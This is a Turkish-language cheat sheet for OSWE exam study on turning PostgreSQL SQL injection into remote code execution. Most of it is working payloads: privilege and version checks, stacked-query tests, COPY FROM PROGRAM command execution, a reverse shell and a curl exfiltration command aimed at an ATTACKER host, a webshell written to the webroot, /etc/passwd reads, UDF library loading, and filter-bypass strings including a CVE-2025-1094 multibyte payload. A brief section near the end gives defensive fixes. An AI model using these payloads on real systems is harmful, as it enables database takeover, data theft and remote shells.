# PostgreSQL Injection → RCE Cheat Sheet (OSWE odaklı + secure code review)
 
> **Kural:** SQLi bulduğunda PostgreSQL'de hedef RCE'dir. Zincir: **injection doğrula → stacked query atabiliyor muyum → superuser/yetki var mı → COPY PROGRAM / large object / UDF ile RCE.** Her adımda yetki kontrol et; yoksa yetki yükselt veya dosya okuma/exfil'e düş.
 
---
 
## 0. Önce yetki ve sürüm tespiti
```sql
SELECT version();                                    -- major sürüm (UDF kütüphanesi buna bağımlı)
SELECT current_setting('is_superuser');              -- 'on' ise superuser
SELECT usesuper FROM pg_user WHERE usename=current_user;
SELECT rolname FROM pg_roles WHERE pg_has_role(current_user,oid,'member'); -- pg_execute_server_program / pg_read_server_files?
```
Blind'de superuser kontrolü time-based:
```sql
1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -
```
 
---
 
## 1. Stacked queries (RCE'nin önkoşulu)
PostgreSQL çoklu statement destekler ama **sink'in client kütüphanesi** izin veriyor mu ona bağlı. İkinci sonuç dönmese bile `pg_sleep` ile side-effect görülebilir.
```sql
id=1; select pg_sleep(10);-- -
```
Çoğu RCE yolu (`CREATE TABLE` + `COPY`) stacked query ister. Driver izin vermiyorsa → subquery/SELECT-only tekniklerine bak.
 
---
 
## 2. RCE — COPY ... FROM/TO PROGRAM (en kolay, önce bunu dene)
9.3+ ile geldi. **Superuser** veya **`pg_execute_server_program`** grubu gerekir.
```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;
```
Reverse shell (tek satır — COPY newline kabul etmez; tek tırnak kaçışı için çift tırnak):
```sql
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"';
```
Exfil (çıktı dönmüyorsa OAST):
```sql
'; copy (SELECT '') to program 'curl http://ATTACKER/?f=`id|base64`'-- -
```
> CVE-2019-9193 olarak raporlandı ama PostgreSQL "feature" deyip düzeltmedi → hâlâ geçerli.
 
---
 
## 3. Dosya okuma / yazma (RCE'ye zemin)
Okuma (`pg_read_server_files` veya superuser):
```sql
SELECT pg_read_file('/etc/passwd', 0, 1000000);
```
Yazma (COPY ile; base64 payload tek satır olmalı):
```sql
copy (select convert_from(decode('<B64>','base64'),'utf-8')) to '/var/www/html/shell.php';
```
 
---
 
## 4. Large objects — `lo_import` / `lo_export`
Dosyayı DB'ye al, geri yaz. **Avantajı:** içerik, import edilen dosyanın **birebir kopyası** olarak export edilir (binary `.so`/`.dll` yüklemede şart — COPY bunu bozar).
```sql
SELECT lo_import('/etc/passwd');                 -- dosyayı LO'ya oku, OID döner
SELECT lo_export(OID, '/tmp/out');               -- LO'yu dosyaya yaz
SELECT lo_from_bytea(OID, decode('<HEX>','hex')); -- byte'ları LO'ya yaz
SELECT lo_unlink(OID);                            -- temizlik
-- debug: SELECT loid,pageno,encode(data,'escape') FROM pg_largeobject;
```
⚠️ Large object'lerde **ACL** olabilir; başkasının oluşturduğuna erişemeyebilirsin ama eski/gevşek ACL'liler exfil için hâlâ okunabilir.
 
---
 
## 5. UDF ile RCE (en ileri — "OSWE kası")
C ile paylaşımlı kütüphane derle, `pg_largeobject` ile yükle, UDF olarak tanımla.
```sql
CREATE OR REPLACE FUNCTION sys(cstring) RETURNS int AS '/tmp/payload.so','sys' LANGUAGE C STRICT;
SELECT sys('id');
```
Kritik bağımlılıklar:
- Kütüphane **platforma** (Linux `.so` / Windows `.dll`) ve **major PostgreSQL sürümüne** bağımlı — tutmazsa yüklenmez.
- Windows DLL'de kod `DllMain`'e konursa, fonksiyonu çağırmaya gerek yok — **sadece yüklemek** reverse shell'i tetikler.
- **En yeni sürümlerde** superuser artık istediği yerden shared library yükleyemiyor (kısıtlandı) → `/tmp` veya izinli dizin gerekir.
 
---
 
## 6. SQLi yardımcı teknikleri (bu sayfadan)
 
### 6a. Veri exfil — XML tek satırda
```sql
SELECT query_to_xml('select * from pg_user', true, true, '');  -- sorgu sonucunu tek XML değere
SELECT database_to_xml(true, true, '');                        -- tüm DB tek satır (büyükse DoS riski)
```
Blind/error-based'te çok satırı tek cevaba sığdırmak için ideal.
 
### 6b. Filtre/WAF bypass — hex string
String'i hex geçip `convert_from` ile çöz (tırnak/keyword filtresini atlar):
```sql
; select query_to_xml(convert_from('\x73656c...','UTF8'),true,true,'')-- -
```
 
### 6c. Yasak tırnak (quote) bypass
```sql
SELECT CHR(65)||CHR(87)||CHR(65)||CHR(69);   -- string'i CHR ile kur (temel sorgular)
SELECT $$hacktricks$$;                         -- dollar-quoting, tırnaksız
SELECT $TAG$hacktricks$TAG$;
```
 
### 6d. Invalid multibyte bypass (CVE-2025-1094)
Backend input'u `PQescapeStringConn`/`pg_escape_string` ile kaçırıp `psql`'e pipe ediyorsa: `0xC0` gibi bir lead byte 2 byte "sahiplenir", sonraki `'` kaçırılmadan geçer. `psql` geçersiz diziyi reddedince ham `'` string'i kapatır → SQLi, hatta `\!` meta-komutuyla komut çalıştırma.
```
hax\xC0'; \! id #
```
Black-box sinyal: `invalid byte sequence for encoding "UTF8": 0xc0 0x27` hatası veya sadece bu durumda davranış değişimi. (GBK quote bypass'ın psql parser'daki hâli.)
 
---
 
## 7. Network — dblink (privesc / port scan / exfil)
`dblink` modülü başka PostgreSQL instance'lara bağlanır, outbound TCP açar. `COPY FROM` ile birleşince privesc, port tarama, NTLM challenge yakalama, exfil. `lo_import` ile okunan dosyanın OID'sini `dblink_connect` bağlantı string'ine gömüp saldırgan endpoint'e OOB exfil yapılabilir (dblink extension + outbound erişim gerekir).
 
---
 
## 8. Secure code review (mülakat)
PostgreSQL'e özel RCE'yi mümkün kılan iki kök neden: **injection** + **aşırı yetkili DB kullanıcısı**.
 
**Fix:**
- **Parameterized query / prepared statement** — injection'ı baştan kes (string concat yok).
- **Least privilege DB user:** uygulama **asla superuser** ile bağlanmasın. `pg_execute_server_program`, `pg_read_server_files`, `pg_write_server_files` gruplarını verme.
- Gerekmiyorsa `COPY TO/FROM PROGRAM`, `dblink`, gereksiz extension'ları devre dışı bırak.
- PostgreSQL ve client (libpq/psql) sürümlerini güncel tut (CVE-2025-1094).
 
**Mülakat cümlesi:** *"PostgreSQL'de SQLi tek başına veri sızdırır; asıl tehlike uygulamanın superuser ile bağlanması. O zaman COPY FROM PROGRAM ile direkt komut, large object + UDF ile shared library yükleyip RCE olur. Fix iki katmanlı: parameterized query ile injection'ı kesmek, ve DB kullanıcısını least-privilege yapıp superuser/pg_execute_server_program yetkilerini vermemek. Code review'da hem sorgu kurulumuna hem connection string'deki kullanıcı yetkisine bakarım."*
 
---
 
## 9. Metodoloji
1. Injection doğrula (`'`, `pg_sleep(10)`).
2. Stacked query geçiyor mu? (`; select pg_sleep(10)`)
3. Yetki tespiti: `is_superuser`, grup üyelikleri, `version()`.
4. Superuser/pg_execute_server_program → **COPY FROM PROGRAM** (en hızlı RCE).
5. Olmazsa → dosya yazma (webroot'a shell) veya **large object + UDF** (sürüm/platform uyumlu `.so`).
6. Çıktı dönmüyorsa → `query_to_xml` ile exfil veya OAST (`copy ... to program 'curl ...'`).
7. Filtre varsa → hex (`convert_from`), `CHR`/`$$`, multibyte bypass.
 
---
 
## Kaynaklar
- HackTricks — PostgreSQL injection (`book.hacktricks.xyz/.../postgresql-injection`) + alt sayfalar: `rce-with-postgresql-extensions`, `big-binary-files-upload-postgresql`
- HackTricks — 5432,5433 Pentesting Postgresql (servise doğrudan erişim)
- PayloadsAllTheThings — PostgreSQL Injection.md
- Trustwave/Greenwolf — COPY TO PROGRAM RCE (9.3+)
- InfoSec Writeups — UDF to RCE kütüphane derleme (OSWE)
- Resmi docs — large objects (lo-funcs), CVE-2025-1094 advisory
 
---
 
## Çözülen / çalışılan
- [ ] COPY FROM PROGRAM — basit komut + reverse shell (lab/Docker)
- [ ] Large object lo_import/lo_export — dosya oku/yaz
- [ ] UDF reverse shell — `.so` derle + yükle (sürüm uyumlu)
- [ ] query_to_xml exfil + hex/quote bypass
 
> **Lab kurulum (Docker):** `docker run -d -e POSTGRES_PASSWORD=pass -p 5432:5432 postgres:10.18` → superuser ile bağlan, üç tekniği de dene. UDF için aynı major sürümün `postgresql-server-dev` paketiyle `.so` derle.
 